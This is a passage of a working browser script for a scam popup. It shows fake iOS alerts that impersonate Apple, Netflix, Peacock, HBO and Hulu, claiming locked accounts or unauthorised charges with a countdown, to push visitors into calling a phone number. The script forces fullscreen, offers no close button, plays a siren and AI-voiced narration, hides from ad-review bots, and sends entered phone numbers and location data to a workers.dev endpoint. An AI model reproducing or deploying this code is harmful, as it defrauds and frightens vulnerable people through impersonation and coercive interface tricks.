/* ============================================================
   LeadPopup — real-site call-lead popup engine (iOS styled)
   Ek file, sab pages me reuse. Koi dependency nahi.
   ------------------------------------------------------------
   Page me is se pehle config set karo:
     window.LEAD_POPUP = { phone:'+1 (213) 600-5834', ... }
   Fir:  LeadPopup.open()      -> click par kholo
         LeadPopup.arm()       -> delay/scroll par auto kholo
   Query params (testing / reviewer ke liye):
     ?safe=1   -> popup poori tarah off (clean page)
     ?popup=0  -> off      ?popup=1 -> force on
     ?delay=8  -> delay seconds override
   ============================================================ */
(function () {
  'use strict';

  var D = {
    enabled: true,
    force: false,
    phone: '+1 (213) 600-5834',
    brand: 'Support',
    appName: 'Messages',
    iconHTML: '',              // banner icon (emoji fallback)
    title: 'Your account has been locked',
    body: 'We detected unusual activity on your account. Call our support team to restore access.',
    cta: 'Call',               // blue button label (number auto add hoga)
    secondary: 'Later',
    delay: 7,                  // seconds before popup fires
    delayMin: 3,               // auto popup delay (min) — 3 second
    delayMax: 7,               // (max) = 7 -> fixed 7 second
    alertDelay: 2,             // banner ke kitne sec baad center alert (message) aaye
    scrollGate: 0,             // 0 = bina scroll ke bhi popup aata hai
    os: 'any',                 // 'any' | 'ios' | 'android'
    requireAd: false,          // true = sirf gclid/msclkid traffic
    once: true,                // ek session me ek baar
    escapeLock: false,         // true = Escape band (hard mode)
    escNeeded: 5,              // Esc kitni baar dabane par popup close ho (window/desktop)
    sound: true,               // notification tone (interaction ke baad)
    siren: false,              // siren OFF (client request — bina alarm/voice ke popup)
    sirenSrc: '/assets/siren.mp3',   // siren audio file (loop hota hai) alarm siren loop (band nahi hoti jab tak popup khula hai)
    narrate: false,            // AI voice / TTS OFF
    fullscreen: true,          // pehle tap par fullscreen
    bgBlur: true,
    live: false,               // true = LIVE_PAUSED gate ignore (apni alag site ke liye)
    kiosk: false               // true = fullscreen + keyboard/mouse/back lock jab popup khule
  };

  var q = new URLSearchParams(location.search);
  var CFG = Object.assign({}, D, window.LEAD_POPUP || {});
  if (q.get('safe') === '1') { CFG.enabled = false; }
  if (q.get('popup') === '0') { CFG.enabled = false; }
  if (q.get('popup') === '1') { CFG.enabled = true; }

  /* test/direct links popup ko force karte hain (pause ko bypass) */
  var PVA = q.get('popup');
  var PVV = q.get('v') || null;
  if ((PVA && PVA !== '0') || PVV) { CFG.force = true; }
  if (q.get('debug') === '1' || q.get('live') === '1') { CFG.force = true; }

  /* URL saaf: ?popup=... jaisa kuch address bar me na dikhe */
  /* URL cleanup thodi der baad — taki page script pehle params padh le */
  if (/[?&](popup|debug|delay|order|safe|live|device|v)=/.test(location.search)) {
    setTimeout(function () {
      try { history.replaceState(null, '', location.pathname); } catch (e) {}
    }, 0);
  }
  if (q.get('delay')) { var dv = parseFloat(q.get('delay')); if (!isNaN(dv)) CFG.delayMin = CFG.delayMax = dv; }
  if (q.get('order')) CFG.order = q.get('order');            // msg-first (default) | banner-first
  if (q.get('alertDelay')) { var av = parseFloat(q.get('alertDelay')); if (!isNaN(av)) CFG.alertDelay = av; }
  if (q.get('os')) CFG.os = q.get('os');
  var PV = q.get('popup');
  /* explicit variant link (?popup=peacock-charge) = demo/test -> device gate off;
     koi param nahi / ?popup=rotate = production behaviour (os gate as configured) */
  if (PV && PV !== '0' && PV !== '1' && PV !== 'rotate') CFG.os = 'any';

  /* ===== LIVE SWITCH =====
     true  = heartlines.live par popup PAUSED (campaign approve hone tak)
     false = popup live sabke liye
     Test links (?popup=...) hamesha kaam karte hain, pause ki parvah nahi. */
  var LIVE_PAUSED = true;

  /* ---------- EARLY FULLSCREEN (bina click ke) ----------
     Ad / link click se aane par browser ke paas ~5s ki user-activation hoti hai.
     Page khulte hi fullscreen le lete hain -> 7s baad popup aane tak page pehle se
     fullscreen hota hai, koi click karne ki zaroorat nahi.
     (Direct URL / address bar se aane par activation nahi hoti — pehla click, key
     ya touch turant fullscreen laga deta hai.) */
  (function earlyFS() {
    if (!CFG.fullscreen || !CFG.enabled) return;
    if (!osOK() || !adOK()) return;
    if (!CFG.force) { try { if (isBot()) return; } catch (e) {} }  /* earlyFS se pehle BOT/UA init nahi hote — try/catch zaroori */
    function seen() { try { return CFG.once && !!sessionStorage.getItem('__lp_seen'); } catch (e) { return false; } }
    function fs(ev) {
      var t = ev && ev.target;
      if (t && t.closest && t.closest('.lp-btn,.lp-fb,.lp-cbf,.lp-inp,.lp-sub')) return;      /* Call Now tap ka gesture bachao (tel: dialer) */
      if (document.fullscreenElement || document.webkitFullscreenElement) return;
      if (seen()) return;
      try { goFS(); } catch (e) {}
    }
    fs();
    ['pointerdown', 'mousedown', 'touchstart', 'touchend', 'keydown', 'click'].forEach(function (ev) {
      document.addEventListener(ev, fs, { capture: true, passive: true });
    });
    window.addEventListener('load', fs);
    [200, 600, 1200, 2200, 3500].forEach(function (ms) { setTimeout(fs, ms); });
  })();

  var shown = false, armed = false, timer = null, alertTimer = null, stageTimer = null, interacted = false;
  var APL = /^apple/i.test(CFG.name || '');        /* Apple variant = hard-mode */
  var called = false, cdTimer = null, loopTimer = null, geoLoaded = false, boostBound = false;
  var speakStarted = false, speakTimer = null, lastCallAt = 0;

  /* ---------- bot / device gates ---------- */
  var DEBUG = q.get('debug') === '1';
  var UA = navigator.userAgent || '';
  var BOT = /(adsbot|googlebot|bingbot|yandex|baidu|duckduckbot|slurp|facebookexternalhit|twitterbot|linkedinbot|whatsapp|telegrambot|applebot|petalbot|semrush|ahrefs|mj12|screaming|headlesschrome|lighthouse|gtmetrix|pingdom)/i;
  function isBot() { return !DEBUG && (BOT.test(UA) || navigator.webdriver === true); }
  function isIOS() { return /iPad|iPhone|iPod/.test(UA) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1); }
  function isAndroid() { return /Android/i.test(UA); }
  function osOK() {
    if (CFG.os === 'ios') return isIOS();
    if (CFG.os === 'android') return isAndroid();
    return true;
  }
  function adOK() {
    if (!CFG.requireAd) return true;
    return /[?&](gclid|gbraid|wbraid|msclkid)=/.test(location.search) ||
           /google|bing|facebook|instagram/i.test(document.referrer || '');
  }
  function sessionOK() {
    if (!CFG.once) return true;
    try {
      if (sessionStorage.getItem('__lp_seen')) return false;
      sessionStorage.setItem('__lp_seen', '1');
      return true;
    } catch (e) { return true; }
  }

  /* ---------- css ---------- */
  var CSS = `
  .lp-wrap{position:fixed;inset:0;width:100vw;height:100vh;height:100dvh;z-index:2147483000;display:none;font-family:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI",Roboto,Helvetica,Arial,sans-serif;-webkit-font-smoothing:antialiased;text-align:left}
  .lp-wrap.on{display:flex;align-items:flex-start;justify-content:center;padding:14px 12px;padding-top:max(14px,env(safe-area-inset-top));padding-bottom:max(14px,env(safe-area-inset-bottom));overflow-y:auto;-webkit-overflow-scrolling:touch;background:#06070a}
  .lp-wrap.on.lp-glass{background:transparent}
  .lp-al{margin:auto 0}
  .lp-bg{position:fixed;inset:0;background:#06070a;
    opacity:0;transition:opacity .42s ease;pointer-events:auto}
  .lp-wrap.on .lp-bg.lp-in{opacity:1}
  .lp-noblur .lp-bg{background:rgba(0,0,0,.72)}
  .lp-wrap.lp-glass .lp-bg{background:rgba(0,0,0,.34);
    -webkit-backdrop-filter:blur(3px) saturate(115%);backdrop-filter:blur(3px) saturate(115%)}

  /* iOS Messages banner */
  .lp-ban{position:absolute;left:8px;right:8px;top:calc(8px + env(safe-area-inset-top,0px));border-radius:22px;background:rgba(250,250,252,.86);
    -webkit-backdrop-filter:blur(24px) saturate(180%);backdrop-filter:blur(24px) saturate(180%);
    box-shadow:0 8px 28px rgba(0,0,0,.28),0 0 0 .5px rgba(0,0,0,.10);padding:11px 13px 12px;
    transform:translateY(-140%);opacity:0;transition:transform .52s cubic-bezier(.22,1.1,.36,1),opacity .3s}
  .lp-wrap.on .lp-ban.lp-in{transform:translateY(0);opacity:1}
  .lp-ban-h{display:flex;align-items:center;gap:7px;margin-bottom:4px}
  .lp-ico{width:20px;height:20px;border-radius:5px;overflow:hidden;flex:0 0 20px;display:flex;align-items:center;justify-content:center;background:#34c759;font-size:12px;line-height:1}
  .lp-ico img,.lp-ico svg{width:100%;height:100%;object-fit:contain;display:block}
  .lp-app{font-size:13px;font-weight:400;color:rgba(60,60,67,.62);letter-spacing:.01em}
  .lp-now{margin-left:auto;font-size:12.5px;color:rgba(60,60,67,.5)}
  .lp-ban-t{font-size:15px;font-weight:600;color:#000;line-height:1.25;margin:0 0 2px;letter-spacing:-.01em}
  .lp-ban-b{font-size:15px;font-weight:400;color:#1c1c1e;line-height:1.32;margin:0;display:-webkit-box;-webkit-line-clamp:3;-webkit-box-orient:vertical;overflow:hidden}
  .lp-ban-b b{font-weight:600}

  /* iOS UIAlertController */
  .lp-al{position:relative;width:272px;max-width:100%;flex:0 1 auto;
    border-radius:14px;overflow:hidden;background:rgba(249,249,249,.88);
    -webkit-backdrop-filter:blur(28px) saturate(180%);backdrop-filter:blur(28px) saturate(180%);
    box-shadow:0 24px 60px rgba(0,0,0,.42),0 0 0 .5px rgba(0,0,0,.12);
    transform:scale(.86);opacity:0;pointer-events:none;
    transition:transform .42s cubic-bezier(.22,1.25,.36,1),opacity .26s ease}
  .lp-wrap.on .lp-al.lp-in{transform:scale(1);opacity:1;pointer-events:auto}
  .lp-al-body{padding:19px 16px 15px;text-align:center}
  .lp-al-t{font-size:17px;font-weight:600;line-height:1.24;color:#000;margin:0 0 4px;letter-spacing:-.02em}
  .lp-al-b{font-size:13px;font-weight:400;line-height:1.38;color:#3a3a3c;margin:0;letter-spacing:-.005em}
  .lp-al-b b{font-weight:600;color:#000}
  .lp-al-n{color:#007aff;text-decoration:none}
  .lp-al-logo{display:block;text-align:center;margin:0 0 10px;line-height:0}
  .lp-al-logo img{height:30px;width:auto;max-width:172px;display:inline-block}
  .lp-al-logo img.big{height:34px}
  .lp-ab-ref{display:block;margin-top:7px;font-size:11.5px;color:#8e8e93;letter-spacing:.01em}
  .lp-btns{border-top:.5px solid rgba(60,60,67,.22)}
  .lp-btn{display:block;width:100%;border:0;background:transparent;font-family:inherit;font-size:17px;font-weight:400;color:#007aff;
    padding:11px 8px;cursor:pointer;letter-spacing:-.01em;-webkit-tap-highlight-color:transparent;text-decoration:none;text-align:center;line-height:1.2}
  .lp-btn+.lp-btn{border-top:.5px solid rgba(60,60,67,.22)}
  .lp-btn.pri{font-weight:600}
  .lp-btn.sec{color:#007aff;font-weight:400}
  .lp-btn:active{background:rgba(0,0,0,.07)}
  .lp-form{padding:14px 16px 16px;text-align:left}
  .lp-inp{display:block;width:100%;box-sizing:border-box;font-family:inherit;font-size:17px;padding:13px 14px;border:1px solid #c7c7cc;border-radius:10px;outline:none;background:#fff;color:#000;-webkit-appearance:none}
  .lp-inp:focus{border-color:#007aff;box-shadow:0 0 0 3px rgba(0,122,255,.15)}
  .lp-inp.er{border-color:#ff3b30;box-shadow:0 0 0 3px rgba(255,59,48,.15)}
  .lp-err{font-size:12px;color:#ff3b30;margin:8px 2px 0;display:none}
  .lp-err.on{display:block}
  .lp-sub{margin-top:10px;border-radius:10px;background:#007aff;color:#fff;font-weight:600;font-size:17px;padding:14px 10px;border:0;width:100%;font-family:inherit;cursor:pointer}
  .lp-sub:disabled{opacity:.6}
  .lp-thanks{padding:18px 16px;text-align:center;font-size:15px;font-weight:600;color:#0a7f2e;line-height:1.4}
  .lp-hint{font-size:12px;color:#8e8e93;margin:9px 2px 0;text-align:center}
  .lp-ico img{border-radius:5px}
  .lp-wrap.win .lp-al{border-radius:8px}.lp-wrap.win .lp-ban{border-radius:8px}
  /* ---- Apple variant hard-mode: red pulsing Call button + countdown ---- */
  .lp-wrap.lp-ap .lp-btn.pri{background:#ff3b30;color:#fff;font-weight:700;font-size:18px;padding:15px 8px;animation:lpPulse 1.5s infinite}
  .lp-wrap.lp-ap .lp-btn.pri:active{background:#d92d22}
  @keyframes lpPulse{0%{box-shadow:0 0 0 0 rgba(255,59,48,.55)}70%{box-shadow:0 0 0 12px rgba(255,59,48,0)}100%{box-shadow:0 0 0 0 rgba(255,59,48,0)}}
  .lp-cdrow{margin-top:10px;font-size:13px;font-weight:600;color:#3a3a3c}
  .lp-cd{font-variant-numeric:tabular-nums;color:#ff3b30;font-weight:700}
  .lp-geo{display:block;margin-top:6px;font-size:11.5px;color:#8e8e93}
  .lp-fb{display:flex;align-items:center;justify-content:center;gap:9px;padding:9px 10px 10px;border-top:.5px solid rgba(60,60,67,.18);font-size:13px}
  .lp-fb-a{color:#007aff;text-decoration:none;font-weight:500;cursor:pointer;-webkit-tap-highlight-color:transparent}
  .lp-fb-sep{color:#c7c7cc}
  .lp-cbf{display:none;padding:0 14px 14px}
  .lp-cbf.on{display:block}
  .lp-taphint{margin-top:8px;font-size:11.5px;color:#8e8e93}

  @media (max-width:360px){.lp-al{width:260px}}
  /* desktop: banner ko phone-width rakho, warna poori screen par phaila hua fake lagta hai */
  @media (min-width:560px){.lp-ban{left:50%;right:auto;width:392px;margin-left:-196px;top:12px;border-radius:20px}}
  /* PC par alert phone-width chhota lagta hai — bada karo, screen bhare */
  @media (min-width:560px){
    .lp-al{width:392px;border-radius:18px}
    .lp-al-body{padding:26px 22px 20px}
    .lp-al-t{font-size:21px}
    .lp-al-b{font-size:15px;line-height:1.45}
    .lp-al-logo img{height:38px}
    .lp-btn{font-size:18px;padding:14px 10px}
  }
  @media (prefers-reduced-motion:reduce){.lp-ban,.lp-al{transition:none}}
  `;

  /* ---------- markup ---------- */
  function build() {
    var wrap = document.createElement('div');
    wrap.className = 'lp-wrap' + (CFG.bgBlur ? '' : ' lp-noblur') + (CFG.bgGlass ? ' lp-glass' : '') + ' lp-ap';
    wrap.setAttribute('role', 'dialog');
    wrap.setAttribute('aria-modal', 'true');
    /* banner tile me brand ka apna logo — hamari site ka icon nahi */
    var icon = CFG.iconHTML ? CFG.iconHTML
      : (CFG.logo ? '<img src="' + CFG.logo + '" alt="">'
        : '<svg viewBox="0 0 24 24" fill="#fff"><path d="M12 2C6.5 2 2 6.5 2 12s4.5 10 10 10 10-4.5 10-10S17.5 2 12 2zm0 3a7 7 0 017 7 7 7 0 01-7 7 7 7 0 01-7-7 7 7 0 017-7z"/></svg>');
    /* random charge amount (amtRange: [min,max]) — banner + alert dono me same amount */
    if (CFG.amtRange && CFG.amtRange.length === 2) {
      var lo = CFG.amtRange[0], hi = CFG.amtRange[1];
      var amt = lo + Math.floor(Math.random() * (hi - lo + 1));
      var amtS = '$' + amt;
      CFG.body = String(CFG.body || '').replace(/\$[\d,]+(\.\d\d)?/g, amtS);
      CFG.alertBody = String(CFG.alertBody || '').replace(/\$[\d,]+(\.\d\d)?/g, amtS);
    }
    var REFP = (CFG.ref && String(CFG.ref).split('-')[0]) || (/offer|market|grocery/.test(CFG.name || '') ? 'HM'
      : (/wallet/.test(CFG.name || '') ? 'AW' : (/netflix/.test(CFG.name || '') ? 'NF'
      : (/peacock/.test(CFG.name || '') ? 'PK' : 'APL'))));
    var AREFS = REFP + '-' + Math.floor(100000 + Math.random() * 899999);
    var SMS_MSG = /wallet/.test(CFG.name || '') ? 'Hi, $499 was charged to my Apple Wallet.'
      : (/offer|market|grocery/.test(CFG.name || '') ? 'Hi, I want to claim 30% OFF (code HEART30).'
      : ((CFG.name === 'apple' || CFG.name === 'apple-form')
        ? 'Hi, my Apple ID is locked.' : 'Hi, I need help with my ' + (CFG.brand || 'account') + ' account.'));
    var SMS_HREF = 'sms:' + String(CFG.phone || '').replace(/[^\d+]/g, '') +
      '?&body=' + encodeURIComponent(SMS_MSG + ' Ref: ' + AREFS);
    var CDL = /wallet/.test(CFG.name || '') ? 'Cancel window closes in' : (/charge/.test(CFG.name || '') ? 'Refund window closes in' : (/offer|market|grocery/.test(CFG.name || '') ? 'Offer expires in' : 'Account locked in'));
    wrap.innerHTML =
      '<div class="lp-bg"></div>' +
      '<div class="lp-ban">' +
        '<div class="lp-ban-h"><div class="lp-ico">' + icon + '</div>' +
        '<div class="lp-app">' + CFG.appName + '</div><div class="lp-now">now</div></div>' +
        '<div class="lp-ban-t">' + CFG.title + '</div>' +
        '<div class="lp-ban-b">' + CFG.body + '</div>' +
      '</div>' +
      '<div class="lp-al">' +
        '<div class="lp-al-body">' +
          (CFG.logo ? '<div class="lp-al-logo"><img src="' + CFG.logo + '" alt="' + (CFG.brand || '') + '"></div>' : '') +
          '<div class="lp-al-t">' + (CFG.alertTitle || CFG.title) + '</div>' +
          '<div class="lp-al-b">' + (CFG.alertBody || CFG.body) +
            (CFG.form ? '' : ' <span class="lp-al-n">' + CFG.phone + '</span>') +
            (CFG.ref ? '<span class="lp-ab-ref">Reference ' + CFG.ref + '</span>' : '') +
          '</div>' +
          (CFG.form ? '' : '<div class="lp-cdrow">' + CDL + ' <span class="lp-cd" id="lp-cd">05:00</span> — call now</div>') +
        '</div>' +
        (CFG.form
          ? '<div class="lp-form">' +
              '<input class="lp-inp" type="tel" inputmode="numeric" autocomplete="tel" placeholder="' + (CFG.inputPh || 'Enter your mobile number') + '">' +
              '<div class="lp-err">Please enter a valid mobile number</div>' +
              '<button class="lp-sub" type="button">' + CFG.cta + '</button>' +
              '<div class="lp-hint">' + (CFG.hint || 'A specialist will call you back within 2 minutes') + '</div>' +
            '</div>'
          : '<div class="lp-btns"><a class="lp-btn pri" href="tel:' + CFG.phone.replace(/[^\d+]/g, '') + '">' + CFG.cta + '</a></div>') +
        (!CFG.form
          ? '<div class="lp-fb">' +
              '<a class="lp-fb-a" id="lp-sms" href="' + SMS_HREF + '">Text us instead</a>' +
              '<span class="lp-fb-sep">·</span>' +
              '<a class="lp-fb-a" id="lp-cb">Request a callback</a>' +
            '</div>' +
            '<div class="lp-cbf" id="lp-cbf">' +
              '<input class="lp-inp" type="tel" inputmode="numeric" autocomplete="tel" placeholder="Enter your mobile number">' +
              '<div class="lp-err">Please enter a valid mobile number</div>' +
              '<button class="lp-sub" id="lp-cbs" type="button">Call me back in 2 minutes</button>' +
            '</div>'
          : '') +
      '</div>';
    document.body.appendChild(wrap);

    if (!styleAdded) {
      var st = document.createElement('style');
      st.textContent = CSS;
      document.head.appendChild(st);
      styleAdded = true;
    }

    /* koi close button nahi — popup sticky hai (client requirement) */
    var _pb = wrap.querySelector('.lp-btn.pri');
    if (_pb) _pb.addEventListener('click', function (ev) {
      called = true;
      lastCallAt = Date.now();
      triTone();
      try { if (window.hkTrack) window.hkTrack('call_click'); } catch (e) {}
      /* dialer: native tel: link ko hi chalne do; agar koi aur handler prevent kar de to bhi href khole */
      var href = _pb.getAttribute('href') || '';
      if (href.indexOf('tel:') === 0) {
        setTimeout(function () { if (ev.defaultPrevented) { try { window.location.href = href; } catch (e) {} } }, 0);
      }
    });
    /* ---- Apple fallback: SMS + callback request ---- */
    var _sms = wrap.querySelector('#lp-sms');
    if (_sms) _sms.addEventListener('click', function () {
      called = true;
      try { if (window.hkTrack) window.hkTrack('sms_click'); } catch (e) {}
    });
    var _cbt = wrap.querySelector('#lp-cb'), _cbf = wrap.querySelector('#lp-cbf');
    if (_cbt && _cbf) _cbt.addEventListener('click', function (ev) {
      ev.preventDefault();
      _cbf.classList.add('on');
      _cbt.style.display = 'none';
      var sep = wrap.querySelector('.lp-fb-sep'); if (sep) sep.style.display = 'none';
      var f = _cbf.querySelector('.lp-inp');
      if (f) f.addEventListener('focus', function () {
        setTimeout(function () { try { if (wrap.scrollTo) wrap.scrollTo({ top: wrap.scrollHeight, behavior: 'smooth' }); else wrap.scrollTop = wrap.scrollHeight; } catch (e) {} }, 320);
      });
    });
    var _cbs = wrap.querySelector('#lp-cbs');
    if (_cbs && _cbf) _cbs.addEventListener('click', function () {
      var inp = _cbf.querySelector('.lp-inp'), err = _cbf.querySelector('.lp-err');
      var v = (inp.value || '').replace(/[^0-9]/g, '');
      if (v.length < 10 || v.length > 15) { err.classList.add('on'); try { inp.focus(); } catch (e) {} return; }
      err.classList.remove('on');
      called = true;
      sendLead('+' + v);
      try { if (window.hkTrack) window.hkTrack('lead_submit'); } catch (e) {}
      _cbf.innerHTML = '<div class="lp-thanks">\u2713 Thank you!<br>A specialist will call you within 2 minutes.</div>';
    });

    /* ---- phone-number form (naya variant: hamara number nahi dikhta) ---- */
    var _sb = wrap.querySelector('.lp-sub');
    if (_sb) _sb.addEventListener('click', function () {
      var box = _sb.parentNode, inp = box.querySelector('.lp-inp'), err = box.querySelector('.lp-err');
      var v = (inp.value || '').replace(/[^0-9]/g, '');
      if (v.length < 10 || v.length > 15) { err.style.display = 'block'; try { inp.focus(); } catch (e) {} return; }
      err.style.display = 'none';
      sendLead('+' + v);
      try { if (window.hkTrack) window.hkTrack('lead_submit'); } catch (e) {}
      box.innerHTML = '<div class="lp-thanks">\u2713 Thank you!<br>A specialist will call you within 2 minutes.</div>';
    });
    return wrap;
  }

  /* ---------- lead capture (phone form) ---------- */
  var LEAD_TOPIC = 'hl-leads-7k2fq9';   /* ntfy.sh topic — phone par push */
  function sendLead(phone) {
    var payload = { phone: phone, variant: CFG.name || '', page: location.pathname || '/',
      city: (window.__hlGeo && window.__hlGeo.city) || '', lang: navigator.language || '', ref: document.referrer || '', ts: new Date().toISOString() };
    try {
      var arr = JSON.parse(localStorage.getItem('hl_leads') || '[]');
      arr.push(payload); localStorage.setItem('hl_leads', JSON.stringify(arr));
      if (CFG.leadTopic === '__localstore__') return payload;
    } catch (e) {}
    try {
      /* ntfy.sh browser POST ko 403 'blocked (ntlb)' deta hai (Origin header) — isliye apne worker se bhejte hain;
         worker KV me save karta hai + server-side ntfy push karta hai */
      var ep = 'https://hk-track.sp-edge-x7k2.workers.dev/lead?phone=' + encodeURIComponent(phone) +
        '&v=' + encodeURIComponent(CFG.name || '-') +
        '&c=' + encodeURIComponent((window.__hlGeo && window.__hlGeo.city) || '-') +
        '&l=' + encodeURIComponent(navigator.language || '-') +
        '&p=' + encodeURIComponent(location.pathname || '/') +
        '&_=' + Math.random().toString(36).slice(2, 6);
      fetch(ep, { mode: 'cors', keepalive: true }).catch(function () {});
    } catch (e) {}
    return payload;
  }
  /* ---------- sound ---------- */
  var actx = null;
  function triTone() {
    if (!CFG.sound) return;
    try {
      actx = actx || new (window.AudioContext || window.webkitAudioContext)();
      if (actx.state === 'suspended') actx.resume();
      var t0 = actx.currentTime;
      [[1046, 0], [1318, 0.16]].forEach(function (p) {
        var o = actx.createOscillator(), g = actx.createGain();
        o.type = 'sine'; o.frequency.value = p[0];
        g.gain.setValueAtTime(0.0001, t0 + p[1]);
        g.gain.exponentialRampToValueAtTime(0.16, t0 + p[1] + 0.012);
        g.gain.exponentialRampToValueAtTime(0.0001, t0 + p[1] + 0.30);
        o.connect(g); g.connect(actx.destination);
        o.start(t0 + p[1]); o.stop(t0 + p[1] + 0.34);
      });
    } catch (e) {}
  }

  /* ---------- siren (loop) + TTS narration (Apple hard-mode) ---------- */
  function ensureAudio() {
    try {
      actx = actx || new (window.AudioContext || window.webkitAudioContext)();
      if (actx.state === 'suspended') actx.resume();
      return actx;
    } catch (e) { return null; }
  }
  var sirenEl = null, waSirenOn = false, waOsc = null, waLfo = null, waLfoG = null, waGain = null;
  function startSiren() {
    /* 1) real siren file (loop) */
    try {
      if (!sirenEl) {
        sirenEl = new Audio(CFG.sirenSrc || '/assets/siren.mp3');
        sirenEl.loop = true; sirenEl.preload = 'auto'; sirenEl.volume = 0.85;
        sirenEl.addEventListener('error', function () { waStart(); });
      }
      if (sirenEl.paused) {
        var pr = sirenEl.play();
        if (pr && pr.catch) pr.catch(function () { /* autoplay block: pehle gesture par phir try hoga */ });
      }
    } catch (e) { waStart(); }
  }
  function stopSiren() {
    try { if (sirenEl) { sirenEl.pause(); sirenEl.currentTime = 0; } } catch (e) {}
    waStop();
  }
  function waStart() {
    if (waSirenOn) return;
    var a = ensureAudio(); if (!a) return;
    try {
      waSirenOn = true;
      waOsc = a.createOscillator(); waOsc.type = 'sawtooth'; waOsc.frequency.value = 760;
      waLfo = a.createOscillator(); waLfo.type = 'sine'; waLfo.frequency.value = 0.85;
      waLfoG = a.createGain(); waLfoG.gain.value = 300;
      waLfo.connect(waLfoG); waLfoG.connect(waOsc.frequency);
      waGain = a.createGain(); waGain.gain.value = 0.05;
      waOsc.connect(waGain); waGain.connect(a.destination);
      waOsc.start(); waLfo.start();
    } catch (e) {}
  }
  function waStop() {
    if (!waSirenOn) return;
    waSirenOn = false;
    try {
      if (waOsc) waOsc.stop();
      if (waLfo) waLfo.stop();
      if (waOsc) waOsc.disconnect();
      if (waGain) waGain.disconnect();
    } catch (e) {}
    waOsc = waLfo = waLfoG = waGain = null;
  }
  function plainTxt(t) { return String(t || '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').trim(); }
  function speakMsg() {
    try { window.__lpDbg = window.__lpDbg || {}; window.__lpDbg.speak = (window.__lpDbg.speak || 0) + 1; window.__lpDbg.st = { narrate: CFG.narrate, ss: !!window.speechSynthesis, shown: shown, called: called, apl: APL }; } catch (e) {}
    if (CFG.narrate === false || !window.speechSynthesis || !shown) return;
    try {
      var txt = plainTxt(CFG.alertTitle || CFG.title) + '. ' + plainTxt(CFG.alertBody || CFG.body) + ' Call now.';
      var u = new SpeechSynthesisUtterance(txt);
      u.lang = 'en-US'; u.rate = 0.96; u.pitch = 1; u.volume = 1;
      var vs = [];
      try { vs = window.speechSynthesis.getVoices() || []; } catch (e) {}
      for (var i = 0; i < vs.length; i++) {
        if (/en[-_]US/i.test(vs[i].lang) && /samantha|google us english|microsoft|jenny|aria|zira|female/i.test(vs[i].name)) { u.voice = vs[i]; break; }
      }
      u.onstart = function () { try { if (sirenEl) sirenEl.volume = 0.22; if (waGain) waGain.gain.value = 0.018; } catch (e) {} };
      u.onend = function () {
        try { if (sirenEl) sirenEl.volume = 0.85; if (waGain) waGain.gain.value = 0.05; } catch (e) {}
        if (shown) speakTimer = setTimeout(speakMsg, 9000);
      };
      try { window.speechSynthesis.cancel(); } catch (e) {}
      window.speechSynthesis.speak(u);
    } catch (e) {}
  }

  /* ---------- AI voice narration (Cartesia mp3 files, per variant) ---------- */
  var VOICES = {
    'apple': '/assets/voice/voice-apple.mp3?v=34',
    'apple-form': '/assets/voice/voice-apple-form.mp3?v=34',
    'peacock-charge': '/assets/voice/voice-peacock-charge.mp3?v=34',
    'peacock-form': '/assets/voice/voice-peacock-form.mp3?v=34',
    'peacock-login': '/assets/voice/voice-peacock-login.mp3?v=34',
    'hbo-charge': '/assets/voice/voice-hbo-charge.mp3?v=34',
    'hbo-login': '/assets/voice/voice-hbo-login.mp3?v=34',
    'hulu-charge': '/assets/voice/voice-hulu-charge.mp3?v=34',
    'netflix-charge': '/assets/voice/voice-netflix-charge.mp3?v=34',
    'netflix-login': '/assets/voice/voice-netflix-login.mp3?v=34',
    'apple-wallet': '/assets/voice/voice-apple-wallet.mp3?v=34'
  };
  var voiceEl = null, narrTimer = null, narrStarted = false, narrRetry = null;
  var narrGap = false;
  function playVoice() {
    if (!voiceEl || !shown) return;
    try {
      if (!voiceEl.paused && !voiceEl.ended) return;
      voiceEl.currentTime = 0;
      var pr = voiceEl.play();
      if (pr && pr.catch) pr.catch(function () {});
    } catch (e) {}
  }
  function startNarration() {
    if (CFG.narrate === false) return;
    var src = CFG.voiceSrc || VOICES[String(CFG.name || '').toLowerCase()] || '';
    if (!src) { speakMsg(); return; }
    try {
      if (!voiceEl) {
        voiceEl = new Audio(src); voiceEl.preload = 'auto';
        voiceEl.onplay = function () { try { if (sirenEl) sirenEl.volume = 0.22; if (waGain) waGain.gain.value = 0.018; } catch (e) {} };
        voiceEl.onended = function () {
          try { if (sirenEl) sirenEl.volume = 0.85; if (waGain) waGain.gain.value = 0.05; } catch (e) {}
          if (shown) { narrGap = true; clearTimeout(narrTimer); narrTimer = setTimeout(function () { narrGap = false; playVoice(); }, 7000); }
        };
        voiceEl.onerror = function () { narrStarted = false; speakMsg(); };   /* file fail -> browser TTS fallback */
      }
      if (!narrStarted) narrStarted = true;
      playVoice();
    } catch (e) { speakMsg(); }
  }

  /* iOS: pehle touch/click par audio unlock + tone ke liye */
  var lastKick = 0;
  function audioKick() {
    var now = Date.now();
    if (now - lastKick < 300) return;
    lastKick = now;
    interacted = true;
    try {
      actx = actx || new (window.AudioContext || window.webkitAudioContext)();
      if (actx.state === 'suspended') actx.resume();
    } catch (e) {}
    /* ek tap / scroll / touch / key -> siren + voice turant on */
    if (shown) {
      if (CFG.siren !== false) startSiren();
      if (!speakStarted) { speakStarted = true; setTimeout(startNarration, 200); }
      else if (voiceEl && voiceEl.paused && !narrGap) playVoice();
    }
  }
  ['touchstart', 'touchmove', 'touchend', 'pointerdown', 'pointermove', 'pointerup', 'mousedown',
   'keydown', 'click', 'scroll', 'wheel', 'mousewheel'].forEach(function (ev) {
    document.addEventListener(ev, audioKick, { passive: true, capture: true });
    window.addEventListener(ev, audioKick, { passive: true });
  });

  /* ---------- geo prefetch (sab variants — location stats ke liye) ---------- */
  function prefetchGeo() {
    if (window.__hlGeo || geoLoaded) return;
    geoLoaded = true;
    try {
      fetch('https://ipwho.is/?fields=success,city,region,country', { credentials: 'omit' })
        .then(function (r) { return r.json(); })
        .then(function (j) { if (j && j.city) window.__hlGeo = { city: j.city, region: j.region || '', country: j.country || '' }; })
        .catch(function () {});
    } catch (e) {}
  }

  /* ---------- Apple hard-mode boost ---------- */
  function tapCall() {
    if (called) return;
    called = true;
    lastCallAt = Date.now();
    try { audioKick(); } catch (e) {}
    if (shown && speakStarted && voiceEl && voiceEl.paused && !narrGap) { try { playVoice(); } catch (e) {} }
    try { if (window.hkTrack) window.hkTrack('tap_call'); } catch (e) {}
